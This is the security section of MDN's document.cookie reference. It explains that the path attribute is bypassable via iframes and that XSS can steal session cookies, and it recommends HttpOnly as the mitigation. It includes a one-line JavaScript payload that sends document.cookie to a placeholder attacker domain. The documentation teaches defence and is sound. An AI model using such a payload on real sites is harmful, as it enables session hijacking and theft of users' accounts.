# Document: cookie property: Security

It is important to note that the `path` attribute does _not_ protect against unauthorized reading of the cookie from a different path.
It can be easily bypassed using the DOM, for example by creating a hidden `<iframe>` element with the path of the cookie, then accessing this iframe's `contentDocument.cookie` property.
The only way to protect the cookie is by using a different domain or subdomain, due to the [same origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Defenses/Same-origin_policy).

Cookies are often used in web applications to identify a user and their authenticated session.
Stealing a cookie from a web application leads to hijacking the authenticated user's session.
Common ways to steal cookies include using [social engineering](<https://en.wikipedia.org/wiki/Social_engineering_(security)>) or by exploiting a [cross-site scripting](https://developer.mozilla.org/en-US/docs/Glossary/Cross-site_scripting) (XSS) vulnerability in the application -

```js
new Image().src = `http://www.evil-domain.com/steal-cookie.php?cookie=${document.cookie}`;
```

The `HTTPOnly` cookie attribute can help to mitigate this attack by preventing access to cookie value through JavaScript.
Read more about [Cookies and Security](https://humanwhocodes.com/blog/2009/05/12/cookies-and-security/).

---
Source: MDN Web Docs by Mozilla and contributors, https://developer.mozilla.org/docs/Web/API/Document/cookie. Licence: CC BY-SA 2.5, code examples CC0.
